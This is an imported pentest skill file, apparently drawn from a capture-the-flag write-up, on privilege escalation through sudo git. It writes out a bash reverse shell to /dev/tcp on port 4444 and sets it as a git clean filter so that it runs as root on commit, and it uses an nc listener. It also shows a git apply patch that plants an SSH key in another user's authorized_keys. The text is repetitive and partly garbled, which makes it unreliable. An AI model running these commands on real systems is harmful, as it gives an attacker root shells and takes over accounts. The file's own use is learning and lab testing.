---
id: challenge-sudo-git-privilege-escalation-75693c
name: sudo git privilege escalation
description: If we can commit the git repository as root, we may be able to escalate privileges.
category: pwn
triggers: [sudo git privilege escalation, general, unknown, sudo, git, privilege, escalation]
tools: [netcat, file, git]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-ed9aa8228618
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo git privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-ed9aa8228618.json` (`TECH-7C22FA9FF3807D8A`)
**Source validation:** `imported`

## When to use

- sudo git privilege escalation
- general
- Unknown

## Steps

### 1. Git Add/Commit

If we can commit the git repository as root, we may be able to escalate privileges.

```bash
sudo /usr/bin/git --git-dir=/opt/example/.git --work-tree=/opt/example add -A
sudo /usr/bin/git --git-dir=/opt/example/.git --work-tree=/opt/example commit -m "commit"
```

### 2. Exploitation

1. Create a Payload 2. Set Git Config 3. Commit the Repository Before committing, we need to start a listener in local machine. Then commit with sudo. Now we should get a shell in local terminal.

```bash
echo 'bash -c "bash -i >& /dev/tcp/{target_ip}/4444 0>&1"' > /tmp/revshell
chmod +x /tmp/revshell
```

### 3. Exploitation (command 2)

1. Create a Payload 2. Set Git Config 3. Commit the Repository Before committing, we need to start a listener in local machine. Then commit with sudo. Now we should get a shell in local terminal.

```bash
# Go to the git repository
cd /opt/example
git init
echo '*.php filter=indent' > .git/info/attributes
git config filter.indent.clean /tmp/revshell
```

### 4. Exploitation (command 3)

1. Create a Payload 2. Set Git Config 3. Commit the Repository Before committing, we need to start a listener in local machine. Then commit with sudo. Now we should get a shell in local terminal.

```bash
nc -lvnp 4444
```

### 5. Git Apply

If we can apply the patch for the git repository, we can update the content of arbitrary file.

```bash
sudo /usr/bin/git apply *
```

### 6. Exploitation with SSH Keys

Assume we are currently "user1" user then we want to escalate to be "user2". First we create a new SSH key. New SSH keys (private/public) are generated under /home/user1. Next, add the content of id_rsa.pub into authorized_keys.. Then create a patch. After that, replace the name “user1” with “user2” in the patch file. Now we can apply the patch as root. This command update the target user’s ("user2") authorization_keys to allow us to login with SSH key as "user2".

```bash
cd /home/user1
ssh-keygen -t rsa
Enter file in which to save the key (/home/user1/.ssh/id_rsa): id_rsa
```

### 7. Exploitation with SSH Keys (command 2)

Assume we are currently "user1" user then we want to escalate to be "user2". First we create a new SSH key. New SSH keys (private/public) are generated under /home/user1. Next, add the content of id_rsa.pub into authorized_keys.. Then create a patch. After that, replace the name “user1” with “user2” in the patch file. Now we can apply the patch as root. This command update the target user’s ("user2") authorization_keys to allow us to login with SSH key as "user2".

```bash
cat /home/user1/id_rsa.pub > /home/user1/.ssh/authorized_keys
```

### 8. Exploitation with SSH Keys (command 3)

Assume we are currently "user1" user then we want to escalate to be "user2". First we create a new SSH key. New SSH keys (private/public) are generated under /home/user1. Next, add the content of id_rsa.pub into authorized_keys.. Then create a patch. After that, replace the name “user1” with “user2” in the patch file. Now we can apply the patch as root. This command update the target user’s ("user2") authorization_keys to allow us to login with SSH key as "user2".

```bash
cd /home
git diff user1/.bash_history user1/.ssh/authorized_keys > /tmp/patch
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
